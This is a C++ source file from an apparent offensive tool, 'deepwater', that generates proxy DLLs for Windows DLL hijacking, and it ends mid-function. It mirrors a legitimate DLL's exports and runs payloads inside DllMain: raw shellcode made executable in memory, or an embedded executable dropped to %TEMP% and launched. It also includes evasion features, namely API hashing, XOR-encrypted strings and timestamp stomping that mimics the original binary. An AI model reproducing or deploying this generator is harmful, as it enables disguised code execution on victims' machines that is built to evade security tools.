// language: C++, file: src/proxy.cpp, target: Windows 11, MSVC (C++17)
// deepwater core: proxy-DLL project generation (Phase 4).
//
// Design notes (validated empirically against link.exe/ml64 before coding):
//  * .def export names are emitted VERBATIM — MSVC treats .def quotes as
//    literal characters in the export name (observed), so quoting is never
//    used; names that cannot be represented fail loud instead.
//  * Every export maps onto a per-ordinal jump stub (proxy_stub.asm), so
//    calling conventions are preserved without knowing a single signature,
//    ordinal-only entries survive (NONAME), and forwarded exports resolve
//    through GetProcAddress, which follows forwarders itself.
//  * The original is loaded by absolute path (System32 by default), never by
//    name — a same-named forwarder would resolve back to the proxy itself.
#include "proxy.hpp"
#include "version.hpp"

#include <cstdio>
#include <cstring>
#include <filesystem>
#include <fstream>

namespace deepwater {

namespace {

namespace fs = std::filesystem;

constexpr uint16_t kMachineX86  = 0x014C;
constexpr uint16_t kMachineX64  = 0x8664;
constexpr uint32_t kRtVersion   = 16;      // RT_VERSION (PE spec, resource types)
constexpr uint16_t kLangEnUs     = 0x409;
constexpr size_t   kMaxPath      = 260;    // generated code uses MAX_PATH

template <typename T>
bool rd(const std::vector<uint8_t>& b, size_t off, T& v) {
    if (off + sizeof(T) > b.size()) return false;
    std::memcpy(&v, b.data() + off, sizeof(T));
    return true;
}

// .def / C-string representability. Spaces, quotes, '=' and ';' have meaning
// in a .def EXPORTS line; control bytes break both formats. Fail loud.
bool def_name_ok(const std::string& n) {
    if (n.empty()) return false;
    for (unsigned char c : n) {
        if (c < 0x21 || c == '"' || c == '=' || c == ';' || c == 0x7F) return false;
    }
    return true;
}

std::string cstr_lit(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 2);
    for (char c : s) {
        if (c == '\\' || c == '"') out += '\\';
        out += c;
    }
    return out;
}

std::string wide_lit(const std::string& s) {
    std::string out;
    out.reserve(s.size() + 2);
    for (char ch : s) {
        const unsigned char c = static_cast<unsigned char>(ch);
        if (c == '\\' || c == '"') {
            out += '\\';
            out += static_cast<char>(c);
        } else if (c < 0x20 || c >= 0x7F) {
            out += '?';
        } else {
            out += static_cast<char>(c);
        }
    }
    return out;
}

std::string payload_kind_name(PayloadKind k) {
    switch (k) {
        case PayloadKind::None:      return "none";
        case PayloadKind::MessageBox: return "messagebox";
        case PayloadKind::Shellcode: return "shellcode";
        case PayloadKind::Custom:    return "custom";
        case PayloadKind::PeFile:    return "pefile";
    }
    return "?";
}

// ---- Phase 10: evasion-pack generation-time primitives ----

// FNV-1a, 32-bit. Used twice over: at generation to derive the string-encryption
// key and to bake export-name hash constants; at runtime (in the generated
// source) to hash names read out of the original's export table.
uint32_t fnv1a32(const std::string& s) {
    uint32_t h = 2166136261u;
    for (unsigned char c : s) {
        h ^= c;
        h *= 16777619u;
    }
    return h;
}

std::string hex8(uint32_t v) {
    char b[16];
    std::snprintf(b, sizeof b, "%08X", v);
    return b;
}

// XOR a byte sequence with the low bytes of the key (little-endian byte
// order, matching `k >> ((i & 3) * 8)` in the generated dw_dec).
std::vector<uint8_t> xor_bytes(const std::vector<uint8_t>& plain, uint32_t key) {
    std::vector<uint8_t> out(plain.size());
    for (size_t i = 0; i < plain.size(); ++i) {
        out[i] = static_cast<uint8_t>(
            plain[i] ^ static_cast<uint8_t>(key >> ((i & 3) * 8)));
    }
    return out;
}

// Same idea for UTF-16 units: `k >> ((i & 1) * 16)` in dw_decw.
std::vector<uint16_t> xor_words(const std::vector<uint16_t>& plain, uint32_t key) {
    std::vector<uint16_t> out(plain.size());
    for (size_t i = 0; i < plain.size(); ++i) {
        out[i] = static_cast<uint16_t>(
            plain[i] ^ static_cast<uint16_t>(key >> ((i & 1) * 16)));
    }
    return out;
}

// Runtime value of a wide literal as wide_lit() would spell it (non-printable
// bytes become '?'; backslash and quote survive as themselves). No terminator
// is appended - callers push one after their own tail text, which may carry
// intentional control characters (the payload's newline).
std::vector<uint16_t> wide_units(const std::string& s) {
    std::vector<uint16_t> w;
    w.reserve(s.size());
    for (char ch : s) {
        const unsigned char c = static_cast<unsigned char>(ch);
        w.push_back((c < 0x20 || c >= 0x7F) ? static_cast<uint16_t>('?')
                                            : static_cast<uint16_t>(c));
    }
    return w;
}

// Byte-array initializer text: `{` / `0xNN, ` tokens wrapped at 12 per line /
// `}`. The test-side parser extracts every 0x token between the braces, so
// wrapping is free to change.
std::string hex_arr_u8(const std::vector<uint8_t>& b) {
    std::string s = "{\n";
    for (size_t i = 0; i < b.size(); ++i) {
        if (i % 12 == 0) s += "        ";
        char t[8];
        std::snprintf(t, sizeof t, "0x%02X, ", b[i]);
        s += t;
        if (i % 12 == 11 || i + 1 == b.size()) s += "\n";
    }
    s += "    }";
    return s;
}

std::string hex_arr_u16(const std::vector<uint16_t>& b) {
    std::string s = "{\n";
    for (size_t i = 0; i < b.size(); ++i) {
        if (i % 10 == 0) s += "        ";
        char t[10];
        std::snprintf(t, sizeof t, "0x%04X, ", b[i]);
        s += t;
        if (i % 10 == 9 || i + 1 == b.size()) s += "\n";
    }
    s += "    }";
    return s;
}

bool put_file(const fs::path& p, const std::string& text, std::string& err) {
    std::ofstream f(p, std::ios::binary);
    if (!f) { err = "cannot write " + p.string(); return false; }
    f.write(text.data(), static_cast<std::streamsize>(text.size()));
    if (!f) { err = "write failed " + p.string(); return false; }
    return true;
}

bool put_bytes(const fs::path& p, const std::vector<uint8_t>& b, std::string& err) {
    std::ofstream f(p, std::ios::binary);
    if (!f) { err = "cannot write " + p.string(); return false; }
    if (!b.empty()) f.write(reinterpret_cast<const char*>(b.data()),
                            static_cast<std::streamsize>(b.size()));
    if (!f) { err = "write failed " + p.string(); return false; }
    return true;
}

// build.bat — CRLF line endings (cmd is picky about LF in blocks).
std::string bat_join(const std::vector<std::string>& lines) {
    std::string out;
    for (const auto& l : lines) { out += l; out += "\r\n"; }
    return out;
}

std::string emit_build_bat(const PeImage& img, const ProxyOptions& opts) {
    const bool x64 = img.machine == kMachineX64;
    const std::string vcvars = x64 ? "vcvars64.bat" : "vcvars32.bat";
    const std::string asmtool = x64 ? "ml64" : "ml";

    std::vector<std::string> L;
    L.push_back("@echo off");
    L.push_back(std::string("rem build.bat - generated by ") + kVersion);
    L.push_back("rem compiles the proxy for " + opts.out_name + " (" +
                (x64 ? "x64" : "x86") + "), then stomps TimeDateStamp to match");
    L.push_back("rem the original (0x" +
                [&] { char b[16]; std::snprintf(b, sizeof b, "%08X", img.timestamp); return std::string(b); }() +
                ").");
    L.push_back("setlocal");
    L.push_back("cd /d \"%~dp0\"");
    L.push_back("");
    L.push_back("rem --- MSVC environment (vswhere) ---");
    L.push_back("set \"VSWHERE=%ProgramFiles(x86)%\\Microsoft Visual Studio\\Installer\\vswhere.exe\"");
    L.push_back("if not exist \"%VSWHERE%\" set \"VSWHERE=%ProgramFiles%\\Microsoft Visual Studio\\Installer\\vswhere.exe\"");
    L.push_back("if not exist \"%VSWHERE%\" (echo deepwater: vswhere.exe not found ^& exit /b 1)");
    L.push_back("set \"VSDIR=\"");
    L.push_back("for /f \"usebackq delims=\" %%i in (`\"%VSWHERE%\" -latest -products * -requires Microsoft.VisualStudio.Component.VC.Tools.x86.x64 -property installationPath`) do set \"VSDIR=%%i\"");
    L.push_back("if not defined VSDIR (echo deepwater: no VC toolset found ^& exit /b 1)");
    L.push_back("call \"%VSDIR%\\VC\\Auxiliary\\Build\\" + vcvars + "\" >nul");
    L.push_back("if errorlevel 1 (echo deepwater: " + vcvars + " failed ^& exit /b 1)");
    L.push_back("");
    L.push_back("rem --- compile: resolver/payload + MASM jump stubs ---");
    L.push_back("cl /nologo /c /O2 /MT /EHsc /utf-8 /W3 proxy.cpp");
    L.push_back("if errorlevel 1 exit /b 1");
    L.push_back(asmtool + " /nologo /c proxy_stub.asm");
    L.push_back("if errorlevel 1 exit /b 1");
    L.push_back("");
    L.push_back("rem --- link: the .def drives the export surface; proxy.res (if");
    L.push_back("rem present) was written by deepwater directly - no rc.exe needed ---");
    L.push_back("set \"OBJS=proxy.obj proxy_stub.obj\"");
    L.push_back("if exist proxy.res set \"OBJS=%OBJS% proxy.res\"");
    L.push_back("link /nologo /DLL /DEF:proxy.def %OBJS% /OUT:" + opts.out_name);
    L.push_back("if errorlevel 1 exit /b 1");
    L.push_back("");
    if (!opts.deepwater_exe.empty()) {
        char ts[16];
        std::snprintf(ts, sizeof ts, "0x%08X", img.timestamp);
        L.push_back("rem --- timestamp stomp ---");
        L.push_back("\"" + cstr_lit(opts.deepwater_exe) + "\" stomp \"" +
                    cstr_lit(opts.out_name) + "\" --ts " + ts);
        L.push_back("if errorlevel 1 exit /b 1");
    } else {
        L.push_back("rem (deepwater path unknown: timestamp stomp step omitted)");
    }
    L.push_back("");
    L.push_back("echo deepwater: built %~dp0" + opts.out_name);
    return bat_join(L);
}

} // namespace

// ---------------------------------------------------------------------------
// emitters
// ---------------------------------------------------------------------------

std::string emit_def(const PeImage& img, const ProxyOptions& opts) {
    // LIBRARY carries the original's export-directory module name for parity
    // (case included); fall back to the output name when the target has none.
    std::string lib = !img.export_module.empty() ? img.export_module
                     : !opts.out_name.empty()    ? opts.out_name
                                                 : std::string("proxy");

    std::string out;
    out += std::string("; proxy.def - generated by ") + kVersion + "\n";
    out += "; export mirror of " + (img.export_module.empty() ? lib : img.export_module) + ": " +
           std::to_string(img.exports.size()) + " entries, ordinals verbatim,\n";
    out += "; ordinal gaps preserved, mangled names verbatim (never quoted:\n";
    out += "; MSVC .def quotes become part of the export name), ordinal-only\n";
    out += "; via NONAME. Each entry maps onto a jump stub in proxy_stub.asm.\n";
    out += "LIBRARY \"" + cstr_lit(lib) + "\"\n";
    if (img.exports.empty()) {
        out += "\n; target exports nothing: payload-only proxy\n";
        return out;
    }
    out += "\nEXPORTS\n";
    for (size_t i = 0; i < img.exports.size(); ++i) {
        const ExportEntry& e = img.exports[i];
        out += "  ";
        if (e.name.empty()) {
            out += "dw_stub_" + std::to_string(i) + " @" +
                   std::to_string(e.ordinal) + " NONAME";
        } else {
            out += e.name + " = dw_stub_" + std::to_string(i) + " @" +
                   std::to_string(e.ordinal);
        }
        out += "\n";
    }
    return out;
}

std::string emit_asm(const PeImage& img) {
    const bool x64 = img.machine != kMachineX86;  // default x64 (validated above)
    const std::string tbl  = x64 ? "g_table"  : "_g_table";
    const std::string type = x64 ? "QWORD"    : "DWORD";
    const std::string ptr  = x64 ? "QWORD PTR" : "DWORD PTR";

    std::string out;
    out += std::string("; proxy_stub.asm - generated by ") + kVersion + "\n";
    out += "; One jump stub per export, in export-table order. proxy.cpp holds the\n";
    out += "; resolved address of the ORIGINAL function in " + tbl + ", so each call\n";
    out += "; keeps its exact calling convention (args, return, SSE) without the\n";
    out += "; generator ever knowing a signature.\n";
    out += "EXTERN " + tbl + ":" + type + "\n\n_TEXT SEGMENT\n\n";

    if (img.exports.empty()) {
        // keep ml64/ml happy: a segment with no procedure assembles badly
        out += "dw_stub_unused PROC\n    ret\ndw_stub_unused ENDP\n";
    } else {
        for (size_t i = 0; i < img.exports.size(); ++i) {
            const std::string label = (x64 ? "" : "_") + std::string("dw_stub_") +
                                      std::to_string(i);
            // constant offset, spelled directly: [g_table], [g_table+8], ...
            const std::string ea = i == 0
                ? tbl
                : tbl + "+" + std::to_string(
                      (x64 ? 8u : 4u) * static_cast<unsigned>(i));
            out += label + " PROC\n    jmp " + ptr + " [" + ea + "]\n" +
                   label + " ENDP\n";
            if (i + 1 < img.exports.size()) out += "\n";
        }
    }
    out += "\n_TEXT ENDS\nEND\n";
    return out;
}

std::string emit_cpp(const PeImage& img, const ProxyOptions& opts) {
    const bool x64 = img.machine != kMachineX86;
    const size_t n = img.exports.size();
    const size_t table_n = n == 0 ? 1 : n;

    std::string out;
    out += std::string("// proxy.cpp - generated by ") + kVersion + "\n";
    out += "// target: " + (opts.out_name.empty() ? std::string("?") : opts.out_name) +
           " (" + (x64 ? "x64" : "x86") + "), payload: " + payload_kind_name(opts.payload);
    if (opts.defer) out += " (deferred to thread pool)";
    out += "\n";
    out += "// Regenerate with `deepwater proxy`; do not hand-edit.\n";
    out += "//\n";
    out += "// The original module is loaded by absolute path (System32 unless --real\n";
    out += "// said otherwise) - never by name, because a same-named forwarder would\n";
    if (opts.api_hash) {
        out += "// resolve back to this proxy. Every export is resolved once by FNV-1a\n";
        out += "// hash + name length over the original's own export table (forwarders\n";
        out += "// recurse into the module they name), and the .def maps the export\n";
        out += "// surface onto the jump stubs in proxy_stub.asm.\n";
    } else {
        out += "// resolve back to this proxy. Every export is resolved once with\n";
        out += "// GetProcAddress, which follows forwarded exports, and the .def maps the\n";
        out += "// export surface onto the jump stubs in proxy_stub.asm.\n";
    }
    if (opts.encrypt_strings) {
        out += "// Runtime string literals are XOR-encrypted at generation time and\n";
        out += "// decrypted into stack buffers on use (kKey = FNV-1a of the output name).\n";
    }
    out += "#include <windows.h>\n\n";
    if (opts.payload == PayloadKind::MessageBox ||
        (opts.proof_box && opts.payload != PayloadKind::None)) {
        out += "#pragma comment(lib, \"user32.lib\")  // MessageBoxW\n\n";
    }
    out += "extern \"C\" FARPROC g_table[" + std::to_string(table_n) + "] = { 0 };\n\n";
    out += "namespace {\n\n";
    out += "HMODULE g_real = nullptr;\n\n";

    if (opts.api_hash) {
        out += "// ---- evasion (phase 10): API hashing ----\n";
        out += "// Exports are found by FNV-1a hash + name length over the original's\n";
        out += "// export table; forwarded exports recurse using the forwarder string\n";
        out += "// stored in the ORIGINAL image (\"MODULE.Name\" / \"MODULE.#ord\"). The\n";
        out += "// only export-name material in this file is the hash constants below.\n";
        out += "struct DwExp {\n";
        out += "    unsigned char* base;\n";
        out += "    IMAGE_EXPORT_DIRECTORY* dir;\n";
        out += "    unsigned long size;\n";
        out += "};\n\n";
        out += "unsigned long dw_hash(const char* s) {\n";
        out += "    unsigned long h = 2166136261UL;\n";
        out += "    for (const unsigned char* p = (const unsigned char*)s; *p; ++p) {\n";
        out += "        h ^= *p;\n";
        out += "        h *= 16777619UL;\n";
        out += "    }\n";
        out += "    return h;\n";
        out += "}\n\n";
        out += "bool dw_exp(HMODULE m, DwExp& e) {\n";
        out += "    unsigned char* base = reinterpret_cast<unsigned char*>(m);\n";
        out += "    IMAGE_DOS_HEADER* dos = reinterpret_cast<IMAGE_DOS_HEADER*>(base);\n";
        out += "    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return false;\n";
        out += "    IMAGE_NT_HEADERS* nt =\n";
        out += "        reinterpret_cast<IMAGE_NT_HEADERS*>(base + dos->e_lfanew);\n";
        out += "    if (nt->Signature != IMAGE_NT_SIGNATURE) return false;\n";
        out += "    IMAGE_DATA_DIRECTORY& dd =\n";
        out += "        nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT];\n";
        out += "    if (!dd.VirtualAddress) return false;\n";
        out += "    e.base = base;\n";
        out += "    e.dir = reinterpret_cast<IMAGE_EXPORT_DIRECTORY*>(base + dd.VirtualAddress);\n";
        out += "    e.size = dd.Size;\n";
        out += "    return true;\n";
        out += "}\n\n";
        out += "FARPROC dw_find(const DwExp& e, unsigned long want, unsigned len);\n\n";
        out += "FARPROC dw_idx(const DwExp& e, unsigned idx) {\n";
        out += "    if (!e.dir || idx >= e.dir->NumberOfFunctions) return nullptr;\n";
        out += "    const DWORD* eat =\n";
        out += "        reinterpret_cast<const DWORD*>(e.base + e.dir->AddressOfFunctions);\n";
        out += "    const DWORD rva = eat[idx];\n";
        out += "    if (!rva) return nullptr;\n";
        out += "    unsigned char* p = e.base + rva;\n";
        out += "    unsigned char* lo = reinterpret_cast<unsigned char*>(e.dir);\n";
        out += "    if (p >= lo && p < lo + e.size) {\n";
        out += "        // forwarder: \"MODULE.Name\" or \"MODULE.#123\" - resolve inside the\n";
        out += "        // module it names, never in this image\n";
        out += "        char f[128];\n";
        out += "        unsigned i = 0;\n";
        out += "        const char* s = reinterpret_cast<const char*>(p);\n";
        out += "        while (s[i] && i + 1 < sizeof f) { f[i] = s[i]; ++i; }\n";
        out += "        f[i] = 0;\n";
        out += "        char* dot = f;\n";
        out += "        while (*dot && *dot != '.') ++dot;\n";
        out += "        if (*dot != '.') return nullptr;\n";
        out += "        *dot++ = 0;\n";
        out += "        HMODULE fm = LoadLibraryA(f);\n";
        out += "        if (!fm) return nullptr;\n";
        out += "        if (dot[0] == '#') {\n";
        out += "            unsigned long v = 0;\n";
        out += "            for (const char* q = dot + 1; *q >= '0' && *q <= '9'; ++q)\n";
        out += "                v = v * 10 + static_cast<unsigned long>(*q - '0');\n";
        out += "            return GetProcAddress(fm, MAKEINTRESOURCE(static_cast<WORD>(v)));\n";
        out += "        }\n";
        out += "        DwExp fe;\n";
        out += "        if (!dw_exp(fm, fe)) return nullptr;\n";
        out += "        const unsigned long h = dw_hash(dot);\n";
        out += "        unsigned flen = 0;\n";
        out += "        while (dot[flen]) ++flen;\n";
        out += "        return dw_find(fe, h, flen);\n";
        out += "    }\n";
        out += "    return reinterpret_cast<FARPROC>(e.base + rva);\n";
        out += "}\n\n";
        out += "FARPROC dw_find(const DwExp& e, unsigned long want, unsigned len) {\n";
        out += "    if (!e.dir) return nullptr;\n";
        out += "    const DWORD* names =\n";
        out += "        reinterpret_cast<const DWORD*>(e.base + e.dir->AddressOfNames);\n";
        out += "    const WORD* ords =\n";
        out += "        reinterpret_cast<const WORD*>(e.base + e.dir->AddressOfNameOrdinals);\n";
        out += "    for (DWORD i = 0; i < e.dir->NumberOfNames; ++i) {\n";
        out += "        const char* nm = reinterpret_cast<const char*>(e.base + names[i]);\n";
        out += "        unsigned l = 0;\n";
        out += "        while (nm[l]) ++l;\n";
        out += "        if (l == len && dw_hash(nm) == want) return dw_idx(e, ords[i]);\n";
        out += "    }\n";
        out += "    return nullptr;\n";
        out += "}\n\n";
        out += "FARPROC dw_ord(const DwExp& e, unsigned long ord) {\n";
        out += "    if (!e.dir || ord < e.dir->Base) return nullptr;\n";
        out += "    unsigned long idx = ord - e.dir->Base;\n";
        out += "    if (idx >= e.dir->NumberOfFunctions) return nullptr;\n";
        out += "    return dw_idx(e, static_cast<unsigned>(idx));\n";
        out += "}\n\n";
    }

    if (opts.encrypt_strings) {
        const uint32_t key = fnv1a32(opts.out_name);
        out += "// ---- evasion (phase 10): encrypted strings ----\n";
        out += "// XOR with a per-target key baked at generation time; the literals below\n";
        out += "// are ciphertext and are decrypted into stack buffers on first use.\n";
        out += "void dw_dec(char* d, const unsigned char* s, unsigned n, unsigned long k) {\n";
        out += "    for (unsigned i = 0; i < n; ++i)\n";
        out += "        d[i] = static_cast<char>(\n";
        out += "            s[i] ^ static_cast<unsigned char>(k >> ((i & 3) * 8)));\n";
        out += "}\n";
        out += "void dw_decw(wchar_t* d, const unsigned short* s, unsigned n,\n";
        out += "             unsigned long k) {\n";
        out += "    for (unsigned i = 0; i < n; ++i)\n";
        out += "        d[i] = static_cast<wchar_t>(\n";
        out += "            s[i] ^ static_cast<unsigned short>(k >> ((i & 1) * 16)));\n";
        out += "}\n";
        out += "constexpr unsigned long kKey = 0x" + hex8(key) +
               "UL;  // FNV-1a(\"" + cstr_lit(opts.out_name) + "\")\n\n";
    }

    out += "bool resolve() {\n";
    out += "    char path[MAX_PATH];\n";
    if (opts.encrypt_strings) {
        const uint32_t key = fnv1a32(opts.out_name);
        if (!opts.real_path.empty()) {
            std::vector<uint8_t> plain(opts.real_path.begin(), opts.real_path.end());
            plain.push_back(0);
            out += "    {\n";
            out += "        static const unsigned char kEncPath[] = " +
                   hex_arr_u8(xor_bytes(plain, key)) + ";\n";
            out += "        dw_dec(path, kEncPath, sizeof kEncPath, kKey);  // --real\n";
            out += "    }\n";
        } else {
            const std::string suffix =
                "\\" + (opts.out_name.empty() ? std::string("proxy.dll") : opts.out_name);
            std::vector<uint8_t> plain(suffix.begin(), suffix.end());
            plain.push_back(0);
            out += "    GetSystemDirectoryA(path, MAX_PATH);\n";
            out += "    {\n";
            out += "        static const unsigned char kEncSuf[] = " +
                   hex_arr_u8(xor_bytes(plain, key)) + ";\n";
            out += "        char suf[" + std::to_string(plain.size()) + "];\n";
            out += "        dw_dec(suf, kEncSuf, sizeof kEncSuf, kKey);\n";
            out += "        lstrcatA(path, suf);  // original basename, System32 copy\n";
            out += "    }\n";
        }
    } else if (!opts.real_path.empty()) {
        out += "    lstrcpyA(path, \"" + cstr_lit(opts.real_path) + "\");  // --real\n";
    } else {
        out += "    GetSystemDirectoryA(path, MAX_PATH);\n";
        out += "    lstrcatA(path, \"\\\\" +
               cstr_lit(opts.out_name.empty() ? std::string("proxy.dll") : opts.out_name) +
               "\");  // original basename, System32 copy\n";
    }
    out += "    g_real = LoadLibraryA(path);\n";
    out += "    if (!g_real) return false;\n";
    if (opts.api_hash) {
        out += "    DwExp ex;\n";
        out += "    if (!dw_exp(g_real, ex)) return false;\n";
        for (size_t i = 0; i < n; ++i) {
            const ExportEntry& e = img.exports[i];
            out += "    g_table[" + std::to_string(i) + "] = ";
            if (e.name.empty()) {
                out += "dw_ord(ex, " + std::to_string(e.ordinal) + ");  // @" +
                       std::to_string(e.ordinal) + " ordinal-only\n";
            } else {
                out += "dw_find(ex, 0x" + hex8(fnv1a32(e.name)) + ", " +
                       std::to_string(e.name.size()) + ");  // " + e.name + "\n";
            }
        }
    } else {
        for (size_t i = 0; i < n; ++i) {
            const ExportEntry& e = img.exports[i];
            out += "    g_table[" + std::to_string(i) + "] = GetProcAddress(g_real, ";
            if (e.name.empty()) {
                out += "MAKEINTRESOURCE(" + std::to_string(e.ordinal) + "));  // @" +
                       std::to_string(e.ordinal) + " ordinal-only\n";
            } else {
                out += "\"" + cstr_lit(e.name) + "\");\n";
            }
        }
    }
    if (n > 0) {
        out += "    for (int i = 0; i < " + std::to_string(n) + "; ++i)\n";
        out += "        if (!g_table[i]) return false;  // fail loud, never crash late\n";
    }
    out += "    return true;\n";
    out += "}\n\n";

    out += "// ---- payload (generated for --payload " + payload_kind_name(opts.payload) + ") ----\n";
    out += "void run_payload(HMODULE self) {\n";
    out += "    (void)self;\n";
    if (opts.proof_box && opts.payload != PayloadKind::MessageBox &&
        opts.payload != PayloadKind::None) {
        // The proof box uses the exact caption validate_pair keys its
        // payload-window check on, so an end-to-end test passes for any
        // payload kind, not just MessageBox proxies.
        out += "    // proof box first: the payload's own output may be silent\n";
        out += "    MessageBoxW(nullptr,\n";
        out += "                L\"" + wide_lit(opts.out_name) +
               " proxy active.\\nPayload ran inside DllMain.\",\n";
        out += "                L\"deepwater\", MB_OK | MB_ICONWARNING);\n";
    }
    switch (opts.payload) {
        case PayloadKind::None:
            out += "    // payload disabled (--payload none)\n";
            break;
        case PayloadKind::MessageBox:
            if (opts.encrypt_strings) {
                const uint32_t key = fnv1a32(opts.out_name);
                std::vector<uint16_t> cap_u = wide_units("deepwater");
                cap_u.push_back(0);
                std::vector<uint16_t> txt_u = wide_units(opts.out_name);
                for (const char c : std::string(
                         " proxy active.\nPayload ran inside DllMain."))
                    txt_u.push_back(static_cast<uint16_t>(
                        static_cast<unsigned char>(c)));
                txt_u.push_back(0);
                out += "    wchar_t cap[" + std::to_string(cap_u.size()) +
                       "], txt[" + std::to_string(txt_u.size()) + "];\n";
                out += "    static const unsigned short kEncCap[] = " +
                       hex_arr_u16(xor_words(cap_u, key)) + ";\n";
                out += "    static const unsigned short kEncTxt[] = " +
                       hex_arr_u16(xor_words(txt_u, key)) + ";\n";
                out += "    dw_decw(cap, kEncCap, sizeof kEncCap / sizeof kEncCap[0],\n";
                out += "             kKey);\n";
                out += "    dw_decw(txt, kEncTxt, sizeof kEncTxt / sizeof kEncTxt[0],\n";
                out += "             kKey);\n";
                out += "    MessageBoxW(nullptr, txt, cap, MB_OK | MB_ICONWARNING);\n";
            } else {
                out += "    MessageBoxW(nullptr,\n";
                out += "                L\"" + wide_lit(opts.out_name) +
                       " proxy active.\\nPayload ran inside DllMain.\",\n";
                out += "                L\"deepwater\", MB_OK | MB_ICONWARNING);\n";
            }
            break;
        case PayloadKind::Shellcode:
            out += "    static const unsigned char kPayload[] = {\n";
            for (size_t i = 0; i < opts.shellcode.size(); ++i) {
                if (i % 12 == 0) out += "        ";
                char hb[8];
                std::snprintf(hb, sizeof hb, "0x%02X, ",
                              static_cast<unsigned>(opts.shellcode[i]));
                out += hb;
                if (i % 12 == 11 || i + 1 == opts.shellcode.size()) out += "\n";
            }
            if (opts.shellcode.empty()) out += "        \n";
            out += "    };\n";
            out += "    void* mem = VirtualAlloc(nullptr, sizeof(kPayload),\n";
            out += "                             MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);\n";
            out += "    if (!mem) return;\n";
            out += "    unsigned char* dst = static_cast<unsigned char*>(mem);\n";
            out += "    for (DWORD i = 0; i < sizeof(kPayload); ++i) dst[i] = kPayload[i];\n";
            out += "    DWORD old = 0;\n";
            out += "    if (!VirtualProtect(mem, sizeof(kPayload), PAGE_EXECUTE_READ, &old)) {\n";
            out += "        VirtualFree(mem, 0, MEM_RELEASE);\n";
            out += "        return;\n";
            out += "    }\n";
            out += "    auto entry = reinterpret_cast<void (*)()>(mem);\n";
            out += "    entry();\n";
            out += "    // stub returned: release (a payload that never returns is fine too -\n";
            out += "    // the allocation dies with the process)\n";
            out += "    VirtualFree(mem, 0, MEM_RELEASE);\n";
            break;
        case PayloadKind::PeFile:
            // raw PE embedded as a byte array; at load time it is written to
            // %TEMP% and started (EXE: detached CreateProcess - never waited
            // on inside DllMain; DLL: LoadLibrary and left loaded)
            out += "    static const unsigned char kPePayload[] = {\n";
            for (size_t i = 0; i < opts.pe_payload.size(); ++i) {
                if (i % 12 == 0) out += "        ";
                char hb[8];
                std::snprintf(hb, sizeof hb, "0x%02X, ",
                              static_cast<unsigned>(opts.pe_payload[i]));
                out += hb;
                if (i % 12 == 11 || i + 1 == opts.pe_payload.size()) out += "\n";
            }
            if (opts.pe_payload.empty()) out += "        \n";
            out += "    };\n";
            out += "    wchar_t temp_dir[MAX_PATH];\n";
            out += "    if (!GetTempPathW(MAX_PATH, temp_dir)) return;\n";
            out += "    wchar_t temp_path[MAX_PATH];\n";
            out += "    if (!GetTempFileNameW(temp_dir, L\"dw\", 0, temp_path))\n";
            out += "        return;\n";
            out += "    HANDLE hf = CreateFileW(temp_path, GENERIC_WRITE, 0, nullptr,\n";
            out += "                                CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL,\n";
            out += "                                nullptr);\n";
            out += "    if (hf == INVALID_HANDLE_VALUE) return;\n";
            out += "    DWORD written = 0;\n";
            out += "    WriteFile(hf, kPePayload, sizeof(kPePayload), &written, nullptr);\n";
            out += "    CloseHandle(hf);\n";
            out += "    if (written != sizeof(kPePayload)) return;\n";
            if (opts.pe_is_dll) {
                out += "    // DLL payload: load it into this process and leave it\n";
                out += "    LoadLibraryW(temp_path);\n";
            } else {
                out += "    // EXE payload: detached launch, never waited on (DllMain)\n";
                out += "    STARTUPINFOW psi{};\n";
                out += "    psi.cb = sizeof(psi);\n";
                out += "    PROCESS_INFORMATION ppi{};\n";
                out += "    if (CreateProcessW(temp_path, nullptr, nullptr, nullptr,\n";
                out += "                       FALSE, 0, nullptr, nullptr, &psi, &ppi)) {\n";
                out += "        CloseHandle(ppi.hThread);\n";
                out += "        CloseHandle(ppi.hProcess);\n";
                out += "    }\n";
            }
            break;
        case PayloadKind::Custom: {
            out += "#include \"payload.inc\"\n";
            break;
        }
    }
    out += "}\n\n";

    if (opts.defer) {
        out += "void CALLBACK payload_work(PTP_CALLBACK_INSTANCE, PVOID ctx, PTP_WORK) {\n";
        out += "    run_payload(static_cast<HMODULE>(ctx));\n";
        out += "}\n\n";
    }
    out += "} // namespace\n\n";
    out += "BOOL APIENTRY DllMain(HMODULE h, DWORD reason, LPVOID) {\n";
    out += "    if (reason == DLL_PROCESS_ATTACH) {\n";
    out += "        DisableThreadLibraryCalls(h);\n";
    out += "        if (!resolve()) return FALSE;  // exports first\n";
    if (opts.defer) {
        out += "        // Thread-pool deferral: the work object is intentionally not\n";
        out += "        // closed - waiting here would hold the loader lock until the payload\n";
        out += "        // finishes (the exact thing deferral avoids), and closing before the\n";
        out += "        // callback runs is invalid. One small per-process leak is the\n";
        out += "        // accepted trade.\n";
        out += "        PTP_WORK work = CreateThreadpoolWork(payload_work, h, nullptr);\n";
        out += "        if (work) SubmitThreadpoolWork(work);\n";
        out += "        else       run_payload(h);\n";
    } else {
        out += "        run_payload(h);\n";
    }
    out += "    }\n";
    out += "    return TRUE;\n";
    out += "}\n";
    return out;
}

std::vector<uint8_t> emit_res(const VersionResource& vr) {
    std::vector<uint8_t> out;
    auto put32 = [&out](uint32_t v) {
        for (int i = 0; i < 4; ++i) out.push_back(static_cast<uint8_t>(v >> (8 * i)));
    };
    auto put16 = [&out](uint16_t v) {
        for (int i = 0; i < 2; ++i) out.push_back(static_cast<uint8_t>(v >> (8 * i)));
    };
    auto zeros = [&out](size_t n) { out.insert(out.end(), n, 0); };

    // null preamble record — identical to rc.exe's (DataSize 0, HeaderSize
    // 0x20, ordinal type 0, ordinal name 0, 16 zero bytes)
    put32(0);
    put32(0x20);
    put16(0xFFFF); put16(0);
    put16(0xFFFF); put16(0);
    zeros(16);

    // the RT_VERSION record: 32-byte header, then data padded to DWORD
    put32(static_cast<uint32_t>(vr.bytes.size()));  // DataSize (unpadded)
    put32(0x20);                                    // HeaderSize
    put16(0xFFFF); put16(static_cast<uint16_t>(kRtVersion));  // type 16
    put16(0xFFFF);
    put16(static_cast<uint16_t>(vr.resource_id ? vr.resource_id : 1));  // name
    zeros(4);                                        // +16..19
    put16(0x0030);                                   // +20..21 (as rc.exe writes)
    put16(vr.language);                              // +22..23 language
    zeros(8);                                        // +24..31

    out.insert(out.end(), vr.bytes.begin(), vr.bytes.end());
